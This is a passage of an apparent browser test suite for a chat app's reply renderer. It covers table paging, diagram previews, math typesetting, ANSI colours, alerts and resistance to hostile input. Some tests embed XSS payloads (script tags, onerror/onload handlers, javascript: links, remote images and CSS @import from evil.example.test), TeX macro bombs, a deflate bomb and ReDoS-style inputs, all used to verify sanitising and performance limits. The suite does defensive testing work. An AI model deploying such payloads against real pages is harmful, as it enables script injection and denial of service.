    ['assert', 'the first 50 rows are drawn and the next come 500 at a time', (Fam, a) => {
      const root = document.querySelector(a); const rows = () => root.querySelectorAll('tbody tr').length;
      if (rows() !== 50) return 'rows ' + rows();
      const more = Array.from(root.querySelectorAll('.fam-tx-trunc > button')).find((b) => /Show 500 more rows/.test(b.textContent));
      if (!more) return 'no paged button';
      more.click(); return rows() === 550 || 'rows after ' + rows();
    }, ITEM('rd10b'), { timeout: 8000 }],
    ['assert', 'a 2,000 by 2,000 CSV (a wide header over one-cell rows) is drawn in under 100 ms', () => {
      const source = ','.repeat(1999) + '\n' + 'a\n'.repeat(2000);
      window.__wide = null;
      const t0 = performance.now();
      Fam.lib.system.reply.draw('csv', source, {}).then((out) => { window.__wide = { ms: performance.now() - t0, node: out.node }; });
      return true;
    }],
    ['assert', 'only one page of it is in the page: 50 rows of 50 columns and the two buttons', () => {
      const w = window.__wide; if (!w) return 'not drawn yet';
      const cells = w.node.querySelectorAll('td, th').length;
      const names = Array.from(w.node.querySelectorAll('button')).map((b) => b.textContent);
      return (w.ms < 100 && cells === 50 + 50 && names.includes('Show 50 more columns') && names.includes('Show 500 more rows')) || Math.round(w.ms) + ' ms, ' + cells + ' cells, ' + names.join('|');
    }],
    ['do', 'ask for more columns, then copy the table as Markdown', (Fam) => {
      window.__copied = null;
      Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: (t) => { window.__copied = t; return Promise.resolve(); } } });
      const node = window.__wide.node;
      const host = document.createElement('div'); host.style.cssText = 'position:fixed;top:60px;left:0;width:340px;height:300px;overflow:auto;z-index:5;background:var(--fam-surface)';
      host.append(node); document.querySelector('.fam-app').append(host);
      node.querySelector('.fam-tx-tbl__cols').click();
      node.querySelector('[aria-label="Copy table"]').click();
    }],
    ['tap', 'Copy as Markdown'],
    ['assert', 'a hundred columns are shown and the copy holds every column and every row', () => {
      const cells = window.__wide.node.querySelectorAll('thead th').length;
      const lines = String(window.__copied).trim().split('\n');
      const header = lines[0].split('|').length - 2;
      return (cells === 100 && header === 2000 && lines.length === 2002 && lines[2001] === '| a |') || [cells, header, lines.length].join(' ');
    }]]),

  // ---------------------------------------------------------------- diagrams and pictures
  C('RD-11', A, 'B3 draw.io and Excalidraw fences draw offline in the Preview | Source box, open full screen, and redraw in dark; a file of another format shows its source', ['US-202'], ['SC-15', 'SC-100'], BOTH, [
    CHAT, GUARD, SAY('rd11', ['```drawio', drawio('Phone'), '```', '```xml', '<mxfile><diagram name="One">' + drawio('A') + '</diagram><diagram name="Two">' + drawio('B') + '</diagram></mxfile>', '```', '```excalidraw', scene([{ type: 'rectangle', x: 0, y: 0, width: 120, height: 60 }, { type: 'text', x: 10, y: 20, width: 60, height: 20, text: 'Hello' }]), '```', '```json', scene([{ type: 'ellipse', x: 0, y: 0, width: 80, height: 40 }]), '```', '```xml', '<note><to>you</to></note>', '```', '```json', '{"a":1}', '```']),
    settled('rd11'),
    ['assert', 'four drawn boxes, each a data: picture; plain xml and json stay code', (Fam, a) => {
      const boxes = Array.from(document.querySelectorAll(a + ' .fam-pv'));
      const imgs = boxes.map((b) => b.querySelector('.fam-pv__box img'));
      return (boxes.map((b) => b.dataset.format + ':' + b.dataset.state).join() === 'drawio:preview,drawio:preview,excalidraw:preview,excalidraw:preview' && imgs.every((i) => i && i.src.indexOf('data:image/svg+xml') === 0 && i.naturalWidth > 0)
        && document.querySelectorAll(a + ' > * > .fam-cb, ' + a + ' .fam-tx-assistant > .fam-cb').length === 2) || boxes.map((b) => b.dataset.format + ':' + b.dataset.state).join();
    }, ITEM('rd11')],
    ['do', 'note the first picture, choose page Two, switch the second box to Source', (Fam, a) => {
      const boxes = document.querySelectorAll(a + ' .fam-pv'); window.__light = boxes[0].querySelector('img').src;
      const select = boxes[1].querySelector('select'); window.__pageOne = boxes[1].querySelector('img').src; select.value = '1'; select.dispatchEvent(new Event('change'));
    }, ITEM('rd11')],
    ['assert', 'page Two is another picture', (Fam, a) => { const img = document.querySelectorAll(a + ' .fam-pv')[1].querySelector('img'); return (!!img && img.src !== window.__pageOne) || 'same'; }, ITEM('rd11')],
    ['do', 'open the first diagram full screen', (Fam, a) => { document.querySelector(a + ' [aria-label="Open diagram full screen"]').click(); }, ITEM('rd11')],
    V('Fit to screen'), ['assert', 'the viewer drew the picture, visibly, in a box that fills the screen', () => {
      const box = document.querySelector('[data-screen="SC-100"] .sc100-box'); const img = box && box.querySelector('img');
      if (!img) return 'no picture';
      const b = box.getBoundingClientRect(); const r = img.getBoundingClientRect();
      return (b.height > 300 && r.height > 20 && r.top >= b.top - 1 && r.bottom <= b.bottom + 1) || Math.round(b.height) + ' ' + Math.round(r.height);
    }], ['tap', 'Close'],
    ['do', 'switch the app to the other theme', (Fam) => { Fam.store.set('settings.theme', Fam.layout.get().theme === 'dark' ? 'light' : 'dark'); }],
    ['assert', 'the drawing was made again for that theme', (Fam, a) => { const img = document.querySelector(a + ' .fam-pv img'); return (!!img && img.src !== window.__light) || 'unchanged'; }, ITEM('rd11')],
    UNHARMED.concat(ITEM('rd11'))]),
  C('RD-12', A, 'B3 diagrams from a hostile reply: script, event handlers, javascript:, remote images, foreignObject and themeCSS imports do nothing, in draw.io, Excalidraw, SVG and Mermaid', ['US-202'], ['SC-15'], BOTH, [
    CHAT, GUARD,
    SAY('rd12', ['```drawio', drawio('&lt;img src=x onerror=window.__pwned=1&gt;&lt;script&gt;window.__pwned=2&lt;/script&gt;', 'shape=image;html=1;image=https://evil.example.test/a.png;link=javascript:window.__pwned=3'), '```',
      '```excalidraw', scene([{ type: 'text', x: 0, y: 0, width: 200, height: 20, text: '</text><script>window.__pwned=4</script>', link: 'javascript:window.__pwned=5' }, { type: 'image', fileId: 'f1', x: 0, y: 30, width: 20, height: 20 }, { type: 'embeddable', x: 0, y: 60, width: 40, height: 20, link: 'https://evil.example.test' }], { files: { f1: { dataURL: 'https://evil.example.test/x.png' } } }), '```',
      '```svg', '<svg width="80" height="30" onload="window.__pwned=6"><script>window.__pwned=7</script><image href="https://evil.example.test/i.png" width="10" height="10"/><foreignObject width="80" height="30"><img xmlns="http://www.w3.org/1999/xhtml" src="x" onerror="window.__pwned=8"/></foreignObject><a href="javascript:window.__pwned=9"><rect width="80" height="30"/></a></svg>', '```',
      '```mermaid', 'graph LR', '  A["<img src=https://evil.example.test/m.png onerror=window.__pwned=10>"] --> B["<script>window.__pwned=11</script>"]', '  click A "javascript:window.__pwned=12"', '```',
      '```mermaid', '%%{init: {"securityLevel":"loose","htmlLabels":true,"themeCSS":"@import url(https://evil.example.test/c.css); rect { fill: url(https://evil.example.test/f.svg#a) }"}}%%', 'graph LR', '  C --> D', '```']),
    settled('rd12'), ['adv', 1000],
    ['assert', 'the one with settings of its own waits for a tap', (Fam, a) => document.querySelectorAll(a + ' .fam-pv--mermaid')[1].dataset.state === 'gated' || document.querySelectorAll(a + ' .fam-pv--mermaid')[1].dataset.state, ITEM('rd12')],
    ['do', 'draw it', (Fam, a) => { document.querySelector(a + ' .fam-pv__gate button').click(); }, ITEM('rd12')],
    ['assert', 'it is drawn', (Fam, a) => document.querySelectorAll(a + ' .fam-pv--mermaid')[1].dataset.state === 'preview' || document.querySelectorAll(a + ' .fam-pv--mermaid')[1].dataset.state, ITEM('rd12'), { timeout: 15000 }], ['adv', 1000],
    UNHARMED.concat(ITEM('rd12')),
    ['assert', 'no live svg keeps a remote url() or @import', (Fam, a) => !/url\(\s*["']?https?:|@import/i.test(Array.from(document.querySelectorAll(a + ' svg style, ' + a + ' svg [style]')).map((e) => (e.localName === 'style' ? e.textContent : e.getAttribute('style'))).join(' ')) || 'remote css left', ITEM('rd12')]]),
  C('RD-13', A, 'B3 huge input: a compressed draw.io page that inflates past the limit and an Excalidraw scene past the drawing budget show their source with a reason; the page stays responsive', ['US-202'], ['SC-15'], ['phone'], [
    CHAT,
    ['do', 'add a deflate bomb page and a two-million-line text', async (Fam) => {
      const zeros = new Uint8Array(40 * 1024 * 1024);
      const packed = new Uint8Array(await new Response(new Blob([zeros]).stream().pipeThrough(new CompressionStream('deflate-raw'))).arrayBuffer());
      let bin = ''; for (let i = 0; i < packed.length; i += 1) bin += String.fromCharCode(packed[i]);
      const bomb = '<mxfile><diagram name="p">' + btoa(bin) + '</diagram></mxfile>';
      const lines = JSON.stringify({ type: 'excalidraw', elements: [{ type: 'text', x: 0, y: 0, width: 10, height: 10, text: '\n'.repeat(2000000) }] });
      Fam.store.update('transcripts.s01', (l) => l.concat([{ id: 'rd13', type: 'assistant', ts: Fam.clock.now(), text: '```drawio\n' + bomb + '\n```\n\n```excalidraw\n' + lines + '\n```' }]));
    }],
    ['assert', 'both boxes show "too large to draw" and their source', (Fam, a) => {
      const boxes = Array.from(document.querySelectorAll(a + ' .fam-pv'));
      const text = boxes.map((b) => b.dataset.state + ' ' + b.querySelector('.fam-pv__error').textContent);
      return (boxes.length === 2 && text.every((t) => t === 'error Diagram error: it is too large to draw')) || text.join(' | ');
    }, ITEM('rd13'), { timeout: 15000 }]]),

  // ---------------------------------------------------------------- math, ANSI, alerts, quotes
  C('RD-14', A, 'B3 math: $, $$ and ```math are drawn as MathML; money, code and escaped dollars are not; bad TeX shows its source; \\href and macro bombs do nothing', ['US-203'], ['SC-15'], BOTH, [
    CHAT, GUARD,
    SAY('rd14', ['Inline $x^2$ and \\(a+b\\) work.', '', '$$', '\\int_0^1 x\\,dx', '$$', '', '```math', 'e^{i\\pi} + 1 = 0', '```']),
    SAY('rd14n', ['It costs $5 and $10, or US$5 to $7. Code `$x^2$`, escaped \\$y^2\\$, shell $HOME/$PATH.']),
    SAY('rd14h', ['$\\href{javascript:window.__pwned=1}{click}$ $\\frac{$', '', '$$\\def\\a{\\a\\a}\\a$$', '', '$$\\rule{5000em}{5000em}$$']),
    settled('rd14'),
    ['assert', 'four formulas drawn: two inline, one display, one in the box', (Fam, a) => (document.querySelectorAll(a + ' math').length === 4 && document.querySelectorAll(a + ' math[display="block"]').length === 2) || document.querySelectorAll(a + ' math').length + ' formulas', ITEM('rd14'), { timeout: 8000 }],
    ['assert', 'the negatives stay text: no formula, the dollars as written', (Fam, a) => {
      const t = document.querySelector(a).textContent;
      return (!document.querySelector(a + ' math, ' + a + ' .fam-math') && /\$5 and \$10/.test(t) && /\$y\^2\$/.test(t) && /\$HOME\/\$PATH/.test(t)) || t;
    }, ITEM('rd14n')],
    ['assert', 'no link from a formula, errors keep the source, the huge rule is capped, the page answers', (Fam, a) => {
      const root = document.querySelector(a);
      const rule = Array.from(root.querySelectorAll('mspace')).some((m) => parseFloat(m.getAttribute('width')) > 1000);
      return (!root.querySelector('a[href], [href]:not(.fam-rl)') && root.querySelectorAll('.fam-math--error').length >= 2 && !rule) || root.innerHTML.slice(0, 300);
    }, ITEM('rd14h'), { timeout: 8000 }],
    UNHARMED.concat(ITEM('rd14h'))]),
  C('RD-15', A, 'B3 ANSI: terminal colours in output and ansi fences; bold is a bright colour, never weight; every colour reads at 4.5:1 on every code theme', ['US-204'], ['SC-15'], ['phone'], [
    CHAT, SAY('rd15', ['```ansi', '\u001b[31mred\u001b[0m \u001b[1;32mbold green\u001b[0m \u001b[38;5;208morange\u001b[0m \u001b[2J\u001b[Hcleared', '```']),
    ['assert', 'spans carry the colours, one mark stands for the cursor codes, nothing is bold', (Fam, a) => {
      const pre = document.querySelector(a + ' pre');
      const weights = Array.from(pre.querySelectorAll('*')).map((e) => getComputedStyle(e).fontWeight);
      return (pre.querySelector('.fam-ansi-fg-red').textContent === 'red' && pre.querySelector('.fam-ansi-fg-bright-green').textContent === 'bold green' && !!pre.querySelector('.fam-ansi-fg-rgb')
        && pre.textContent === 'red bold green orange \u241bcleared' && weights.every((w) => w === '400')) || pre.textContent;
    }, ITEM('rd15')],
    ['assert', 'all 16 colours of every theme variant are at least 4.5:1 on that theme\'s code background; inline code too on the app surfaces', (Fam) => {
      const ct = Fam.lib.system.codeTheme; const bad = [];
      const app = { light: { surface: '#ececec', fg: '#1f1f1f' }, dark: { surface: '#333333', fg: '#cccccc' } };
      ct.families().forEach((f) => f.variants.forEach((v) => {
        const colours = ct.replyColours(v, app[v.mode]);
        Object.entries(colours).forEach(([name, c]) => { const bg = name === '--fam-ic-fg' ? app[v.mode].surface : v.bg.slice(0, 7); if (ct.contrast(c, bg) < 4.5) bad.push(v.id + ' ' + name); });
      }));
      return bad.length === 0 || bad.slice(0, 8).join(', ');
    }]]),
  C('RD-16', A, 'B3 colours of the three looks: inline code, path and web link read at 4.5:1 on the chat and bubble surfaces, light and dark', ['US-199'], ['SC-15'], ['phone', 'phone:dark'], [
    CHAT, ['assert', 'the three tokens pass on the page background and the second surface', (Fam) => {
      const s = getComputedStyle(document.querySelector('.fam-app')); const v = (n) => s.getPropertyValue(n).trim();
      const bad = [];
      ['--fam-ic-fg', '--fam-link-path', '--fam-link-web'].forEach((fg) => ['--fam-bg', '--fam-surface-2'].forEach((bg) => { const r = Fam.lib.system.codeTheme.contrast(v(fg), v(bg)); if (r < 4.5) bad.push(fg + ' on ' + bg + ' ' + r.toFixed(2)); }));
      return bad.length === 0 || bad.join(', ');
    }]]),
  C('RD-17', A, 'B3 alert blocks show an icon and a word; a marker alone, escaped or later in the quote stays a quote; very deep quoting does not break the chat', ['US-204'], ['SC-15'], BOTH, [
    CHAT, SAY('rd17', ['> [!NOTE]', '> a', '', '> [!tip]', '> b', '', '> [!IMPORTANT]', '> c', '', '> [!WARNING]', '> d', '', '> [!CAUTION]', '> e']),
    SAY('rd17n', ['> [!NOTE]', '', 'x', '', '> \\[!NOTE]', '> escaped', '', '> first', '> [!NOTE]', '', '> [!NOPE]', '> no']),
    ['assert', 'five alerts with their word, each a note landmark', (Fam, a) => Array.from(document.querySelectorAll(a + ' .fam-alert[role="note"] .fam-alert__title')).map((e) => e.textContent).join() === 'Note,Tip,Important,Warning,Caution' || document.querySelector(a).textContent, ITEM('rd17')],
    ['assert', 'no alert from the negatives, four plain quotes', (Fam, a) => (!document.querySelector(a + ' .fam-alert') && document.querySelectorAll(a + ' .fam-tx-quote').length === 4) || document.querySelector(a).innerHTML.slice(0, 200), ITEM('rd17n')],
    ['do', 'add 20,000 nested quote marks and 20,000 unclosed math openers', (Fam) => { Fam.store.update('transcripts.s01', (l) => l.concat([{ id: 'rd17h', type: 'assistant', ts: Fam.clock.now(), text: '>'.repeat(20000) + ' deep\n\n' + '$$ x\n'.repeat(20000) }])); }],
    ['assert', 'the reply is drawn, quoting stops at 32 levels, the reply is paged', (Fam, a) => (document.querySelectorAll(a + ' .fam-tx-quote').length === 32 && /deep/.test(document.querySelector(a).textContent)) || document.querySelectorAll(a + ' .fam-tx-quote').length, ITEM('rd17h'), { timeout: 8000 }]]),
  C('RD-18', A, 'B3 the user\'s own message: lines that start with ">" are quote blocks without blank lines around them; Copy keeps ">"; quoting leaves no blank line', ['US-204'], ['SC-15'], BOTH, [
    CHAT, SAY('rd18', ['> quoted one', '> quoted two', 'my answer', '> > nested', 'a > b is not a quote'], 'user'),
    ['assert', 'two quote blocks (one nested), the answer between them, no empty line', (Fam, a) => {
      const bubble = document.querySelector(a + ' .fam-tx-bubble'); const quotes = bubble.querySelectorAll(':scope > .fam-tx-uquote');
      return (quotes.length === 2 && quotes[0].textContent === 'quoted one\nquoted two' && !!quotes[1].querySelector('.fam-tx-uquote') && /my answer/.test(bubble.textContent) && !/\n\s*\n/.test(bubble.textContent) && /a > b is not a quote$/.test(bubble.textContent)) || JSON.stringify(bubble.textContent);
    }, ITEM('rd18')],
    ['assert', 'the message keeps its ">" lines; quoting text adds the marks and one line break, no blank line', (Fam) => {
      const u = Fam.lib.chat.composer.util; const stored = Fam.store.get('transcripts.s01').find((e) => e.id === 'rd18').text;
      return (/^> quoted one\n> quoted two\n/.test(stored) && u.quoteBlock('a\nb') === '> a\n> b\n' && u.quoteInsertion('', 'a') === '> a\n' && u.quoteInsertion('draft', 'a') === '\n> a\n' && u.quoteInsertion('draft\n', 'a') === '> a\n') || JSON.stringify(u.quoteInsertion('draft', 'a'));
    }]]),

  // ---------------------------------------------------------------- hostile input stays linear
  C('RD-20', A, 'B3 hostile input, 200 KB each: the Markdown parser, quotes, alerts, math and code highlighting stay linear', ['US-200'], ['SC-15'], ['phone'], [
    CHAT, TIMED(['emphasis', 'brackets', 'links', 'backticks', 'autolinkParens', 'hardBreak', 'heading', 'tableRule', 'fence', 'list', 'mathDollar', 'mathBlocks', 'mathBrackets', 'quotes', 'alerts', 'userQuotes', 'html', 'shell']), IN_TIME]),
  C('RD-21', A, 'B3 hostile input, 200 KB each: terminal colours, path detection, CSV, TSV, formulas, draw.io, Excalidraw, SVG, the SVG cleaner and the Mermaid checks stay linear', ['US-201', 'US-202'], ['SC-15'], ['phone'], [
    CHAT, TIMED(['ansi', 'ansiOpen', 'paths', 'pathsDeep', 'pathsDistinct', 'csv', 'csvWide', 'tsv', 'formula', 'braces', 'drawioLabel', 'drawioBroken', 'excalidraw', 'svg', 'cleanCss', 'cleanImport', 'mermaid']), IN_TIME]),
  C('RD-22', A, 'B3 trailing punctuation: 200,000 closing brackets after an address are trimmed in under 50 ms; balanced brackets stay, extra ones go (true and false)', ['US-199'], ['SC-15'], ['phone'], [
    CHAT, ['assert', 'the link finder and the parser answer in under 50 ms each and end the address before the brackets', (Fam) => {
      const text = 'https://a.example/' + ')'.repeat(200000);
      let t0 = performance.now(); const hits = Fam.lib.system.replyLinks.hits(text, null); const finder = performance.now() - t0;
      t0 = performance.now(); const url = Fam.lib.chat.trimUrlEnd(text); const trim = performance.now() - t0;
      return (finder < 50 && trim < 50 && url === 'https://a.example/' && hits.length === 1 && hits[0].url === url) || Math.round(finder) + ' ' + Math.round(trim) + ' ' + url.length;
    }],
    ['assert', 'balanced brackets belong to the address, unbalanced ones and punctuation do not', (Fam) => {
      const trim = Fam.lib.chat.trimUrlEnd;
      const got = ['https://x.test/a_(b)', 'https://x.test/a_(b)).', 'https://x.test/[1]]', 'https://x.test/{a}}!', 'https://x.test/?q="', 'https://x.test/a'].map(trim);
      const want = ['https://x.test/a_(b)', 'https://x.test/a_(b)', 'https://x.test/[1]', 'https://x.test/{a}', 'https://x.test/?q=', 'https://x.test/a'];
      return JSON.stringify(got) === JSON.stringify(want) || got.join(' ');
    }],
    ['assert', 'a table rule, a heading with closing marks and a hard break still parse (negatives of the new rules)', (Fam) => {
      const ast = Fam.lib.chat.parseMarkdown('# Title ##\n\n| a | b |\n|:--|--:|\n| 1 | 2 |\n\nx  \ny\n\n| c |\n| not a rule |');
      const kinds = ast.map((b) => b.t).join();
      return (kinds === 'h,table,p,p' && ast[0].c[0].v === 'Title' && ast[1].align.join() === 'left,right' && ast[2].c.some((n) => n.t === 'br')) || kinds;
    }]]),

  C('RD-23', A, 'B3 hostile input, 64,000 repeats: unclosed brackets, images, emphasis, link targets and the two digest patterns are parsed within 150 ms each', ['US-200'], ['SC-15'], ['phone'], [
    CHAT, ['assert', 'each parse is linear, and real links, emphasis and code spans still parse (true and false)', (Fam) => {
      const parse = Fam.lib.chat.parseMarkdown;
      const digest = Fam.lib.system.digest.parseMessage;
      const cases = {
        brackets: () => parse('[a'.repeat(64000)), images: () => parse('![['.repeat(64000)), underscores: () => parse('_a'.repeat(64000)),
        emphasis: () => parse('*a '.repeat(21000)), targets: () => parse('[a]('.repeat(16000)), ticks: () => parse('``a`'.repeat(16000)),
        numbered: () => digest('Decided for you\n1.' + ' '.repeat(64000) + '\u2028'), fence: () => digest('familiar-digest\n' + '`'.repeat(64000) + '\u2028'),
      };
      const slow = Object.entries(cases).map(([name, run]) => { const t0 = performance.now(); run(); return [name, Math.round(performance.now() - t0)]; }).filter(([, ms]) => ms > 150);
      if (slow.length) return slow.map((x) => x.join(' ') + ' ms').join(', ');
      const shape = JSON.stringify(parse('[a *b*](u(1)) ![i](p) **c** _d_ e_f_ ``g`h`` [open *x')[0].c.filter((n) => n.t !== 'text').map((n) => n.t));
      const items = digest('Decided for you\n1.   Use pnpm\n2.    \n3. Keep npm').items.map((i) => i.n + ':' + i.text);
      return (shape === '["link","image","strong","em","code"]' && items.join() === '1:Use pnpm,3:Keep npm') || shape + ' ' + items.join();
    }]]),
  C('RD-24', A, 'B3 hostile replies of up to 64,000 characters: matrices, macros, formulas, digest lines, hidden characters, mentions, diffs, task lists, pictures, a long code line and quotes are on screen within 0.6 s as one page', ['US-200', 'US-203'], ['SC-15'], ['phone'], [
    CHAT, DRAWN(['matrix', 'macros', 'formulas', 'longFormula', 'numberedFence', 'openFence', 'hidden']), DRAWN_IN_TIME,
    DRAWN(['mentions', 'diff', 'tasks', 'pictures', 'codeLine', 'quotes']), DRAWN_IN_TIME]),
  C('RD-25', A, 'B3 paging keeps everything: numbered lists, long paragraphs, alerts, headings, wide tables, digest cards, mentions and code lines show all their content, page by page or as source (limit, limit + 1)', ['US-200', 'US-201'], ['SC-15'], ['phone'], [
    CHAT,
    ALONE('200 paragraphs', (n) => ({ text: Array.from({ length: n }, (_, i) => 'p' + i).join('\n\n') }), 200),
    ['assert', '200 blocks are one page', () => (!document.querySelector('.fam-tx-trunc > button') && document.querySelectorAll('.fam-tx-p').length === 200) || 'paged'],
    ALONE('201 paragraphs', (n) => ({ text: Array.from({ length: n }, (_, i) => 'p' + i).join('\n\n') }), 201),
    ['assert', 'the 201st waits behind "Show all"', () => { const b = document.querySelector('.fam-tx-trunc > button'); return (b && b.textContent === 'Show all' && document.querySelectorAll('.fam-tx-p').length === 200) || 'not paged at 201'; }],
    ALONE('a list of 3,000 numbered items', (n) => ({ text: Array.from({ length: n }, (_, i) => (i + 1) + '. item ' + (i + 1)).join('\n') }), 3000), ALL_PAGES,
    ['assert', 'every item is there once, with its own number', () => {
      const seen = [];
      for (const list of document.querySelectorAll('.fam-tx-list ol.fam-tx-mdlist')) {
        let n = Number(list.getAttribute('start') || 1);
        for (const li of list.children) { if (li.textContent !== 'item ' + n) return 'number ' + n + ' shows "' + li.textContent + '"'; seen.push(n); n += 1; }
      }
      return (seen.length === 3000 && seen[2999] === 3000) || seen.length + ' items';
    }],
    ALONE('an alert of 3,000 paragraphs, one paragraph of 9,000 words and a heading of 2,000 links', () => ({ text: '> [!NOTE]\n' + Array.from({ length: 3000 }, (_, i) => '> a' + i).join('\n>\n') + '\n\n' + Array.from({ length: 9000 }, (_, i) => 'w' + i).join(' ') + '\n\n# ' + 'https://a.example/x '.repeat(2000) }), 0), ALL_PAGES,
    ['assert', 'one alert title, one heading, and no word or link lost', () => {
      const root = document.querySelector('.fam-tx-assistant');
      const text = root.textContent;
      const words = text.match(/w\d+/g) || [];
      const got = [root.querySelectorAll('.fam-alert__title').length, root.querySelectorAll('h3').length, root.querySelectorAll('.fam-alert .fam-tx-p').length, words.length, root.querySelectorAll('.fam-tx-link').length];
      return (got.join() === '1,1,3000,9000,2000' && words[8999] === 'w8999') || got.join();
    }],
    ALONE('a table of 1,000 columns over 200 short rows', () => ({ text: '|h'.repeat(1000) + '|\n' + '|-'.repeat(1000) + '|\n' + Array.from({ length: 200 }, (_, i) => '|r' + i + '|').join('\n') }), 0), ALL_PAGES,
    ['assert', 'all 1,000 columns and 200 rows are a table', () => { const t = document.querySelector('.fam-tx-table'); return (t.querySelectorAll('th').length === 1000 && t.querySelectorAll('tbody tr').length === 200 && /r199/.test(t.textContent)) || 'columns ' + t.querySelectorAll('th').length; }],
    ALONE('a table of 1,000 columns over 2,000 short rows', () => ({ text: '|h'.repeat(1000) + '|\n' + '|-'.repeat(1000) + '|\n' + Array.from({ length: 2000 }, (_, i) => '|r' + i + '|').join('\n') }), 0), ALL_PAGES,
    ['assert', 'past a million positions the table shows its source, with every row', () => { const pre = document.querySelector('.fam-tx-tbl pre'); return (pre && /\| r0 \|/.test(pre.textContent) && /\| r1999 \|/.test(pre.textContent) && !document.querySelector('.fam-tx-table')) || 'no source'; }],
    ALONE('a digest of 300 questions, the first with 100 answers', () => ({ text: '```familiar-digest\n' + JSON.stringify({ v: 1, items: Array.from({ length: 300 }, (_, i) => ({ kind: 'question', id: 'q' + i, text: 't', options: i ? [] : Array.from({ length: 100 }, (__, k) => ({ label: 'o' + k })) })) }) + '\n```' }), 0),
    ['assert', 'the card starts with 20 rows and 20 answers', () => (document.querySelectorAll('.dig-row').length === 20 && document.querySelectorAll('.dig-opt[data-option]').length === 20) || document.querySelectorAll('.dig-row').length + ' rows'],
    ALL_PAGES,
    ['assert', 'every question and every answer can be reached', () => (document.querySelectorAll('.dig-row').length === 300 && document.querySelectorAll('.dig-opt[data-option]').length === 100) || document.querySelectorAll('.dig-row').length + ' rows'],
    ALONE('a message naming 1,000 files', () => ({ type: 'user', text: Array.from({ length: 1000 }, (_, i) => '@f' + i + '.ts').join(' ') }), 0),
    ['assert', '200 are chips, the rest stay as text', () => { const bubble = document.querySelector('.fam-tx-bubble'); return (bubble.querySelectorAll('.fam-tx-path').length === 200 && /@f999\.ts/.test(bubble.textContent)) || bubble.querySelectorAll('.fam-tx-path').length + ' chips'; }],
    ALONE('one code line of 30,000 characters', () => ({ text: '```js\n' + 'a.'.repeat(15000) + 'end\n```' }), 0),
    ['assert', 'the whole line is there as plain text', () => { const code = document.querySelector('.fam-cb code'); return (code.textContent.length === 30003 && !code.querySelector('[class^="fam-tx-tok"]')) || code.textContent.length; }]]),
  C('RD-26', A, 'B3 formula budget: 2,000 table cells, 8,000 characters and ordinary macros are typeset; a row past 2,000 cells, 8,001 characters and a macro that runs away show their source (TP and TN, limit and limit + 1)', ['US-203'], ['SC-15'], ['phone'], [
    CHAT,
    TYPESET('the limits and ordinary formulas', () => {
      const matrix = (rows, cols) => '\\begin{matrix}' + Array.from({ length: rows }, () => 'a' + '&a'.repeat(cols - 1)).join('\\\\') + '\\end{matrix}';
      return {
        yes: { cells2000: matrix(40, 50), chars8000: 'x'.repeat(8000), pmatrix: '\\begin{pmatrix}1&2&3\\\\4&5&6\\end{pmatrix}', abs: '\\newcommand{\\abs}[1]{|#1|}\\abs{x}+\\abs{y}', reals: '\\def\\R{\\mathbb{R}} x\\in\\R',
          cancel: 'a + \\cancelto{0}{b} + \\llap{c}', cd: '\\begin{CD}a @>>> b \\\\ @VVV @VVV \\\\ c @>>> d\\end{CD}' },
        no: { cells2050: matrix(41, 50), chars8001: 'x'.repeat(8001), runaway: '\\def\\a{' + 'x'.repeat(250) + '}\\def\\b{' + '\\a'.repeat(20) + '}' + '\\b'.repeat(40), forever: '\\def\\a{\\a\\a}\\a' },
      };
    }), TYPESET_OK,
    SAY('rd26', ['$$\\begin{matrix}' + 'a&'.repeat(60) + 'a' + '\\\\a'.repeat(60) + '\\end{matrix}$$']),
    ['assert', 'a refused formula shows its source and says why', (Fam, a) => {
      const box = document.querySelector(a + ' .fam-math');
      return Boolean(box) && !box.querySelector('math') && box.querySelector('.fam-math__tex').textContent.length > 100 && /too large to draw/.test(box.title) || (box ? box.title || box.innerHTML.slice(0, 120) : 'no box');
    }, ITEM('rd26'), { timeout: 8000 }]]),
  C('RD-27', A, 'B3 formula budget, evasions: padded rows hidden behind groups, comments and brackets, CD diagrams, and commands or macros that copy their argument are stopped where they are produced (TN)', ['US-203'], ['SC-15'], ['phone'], [
    CHAT,
    TYPESET('every evasion', () => {
      const matrix = (cell) => '\\begin{matrix}' + ('a&' + cell).repeat(200) + 'a' + '\\\\'.repeat(200) + '\\end{matrix}';
      const rows = '\\\\'.repeat(999) + '\\end{matrix}';
      const copies = '\\def\\d#1{' + '#1'.repeat(7) + '}';
      return { yes: {}, no: {
        brace: matrix('{\\\\}'), substack: matrix('\\substack{a\\\\b}'), left: matrix('\\left.\\\\\\right.'), optional: matrix('\\sqrt[\\\\]{x}'), comment: matrix('%{\n'),
        quad: '\\begin{matrix}\\quad[' + 'a&'.repeat(999) + 'a]' + rows, quadOpen: '\\begin{matrix}' + 'a&'.repeat(999) + 'a\\quad[' + rows,
        cd: '\\begin{CD}a' + ' @>>> a'.repeat(400) + '\\\\'.repeat(901) + '\\end{CD}', copies: copies + '\\d{\\d{\\d{' + '\\frac{x}{y}'.repeat(12) + '}}}',
        copiesDeep: copies + '\\d{'.repeat(8) + 'x' + '}'.repeat(8), doubled: '\\mathllap{'.repeat(16) + 'x' + '}'.repeat(16), tripled: '\\cancelto{x}{'.repeat(12) + 'x' + '}'.repeat(12),
        alias: '\\let\\l\\mathllap' + '\\l{'.repeat(16) + 'x' + '}'.repeat(16), inTable: '\\def\\a{' + '&'.repeat(150) + '}\\begin{matrix}' + '\\a'.repeat(20) + '\\\\'.repeat(20) + '\\end{matrix}',
      } };
    }), TYPESET_OK,
    DRAWN(['nestedRows', 'leftRows', 'macroCopies', 'doubling']), DRAWN_IN_TIME]),
  C('RD-31', A, 'B3 the three bypasses of a source scan (a bracket after \\quad, CD arrows, \\cancelto three times over) draw as source, in time', ['US-203'], ['SC-15'], ['phone'], [
    CHAT, DRAWN(['quadBracket', 'cdArrows', 'tripled']), DRAWN_IN_TIME,
    ['assert', 'each shows its source, not a formula', () => Object.entries(window.__drawn).every(([, d]) => d.elements < 100) || JSON.stringify(window.__drawn)]]),
  C('RD-32', A, 'B3 one budget for the formulas of one page: many that are each allowed stop together, the later ones as source (limit)', ['US-203'], ['SC-15'], ['phone'], [
    CHAT, ALONE('forty formulas of 243 fractions each', () => ({ text: Array.from({ length: 40 }, () => '$' + '\\cancelto{x}{'.repeat(4) + '\\frac{x}{y}'.repeat(3) + '}'.repeat(4) + '$').join(' ') }), 0),
    ['assert', 'some are typeset, the rest show their source, and the page stays within one budget', () => {
      const boxes = Array.from(document.querySelectorAll('.fam-tx-list .fam-math'));
      const drawn = boxes.filter((b) => b.querySelector('math')).length;
      const refused = boxes.filter((b) => b.classList.contains('fam-math--error')).length;
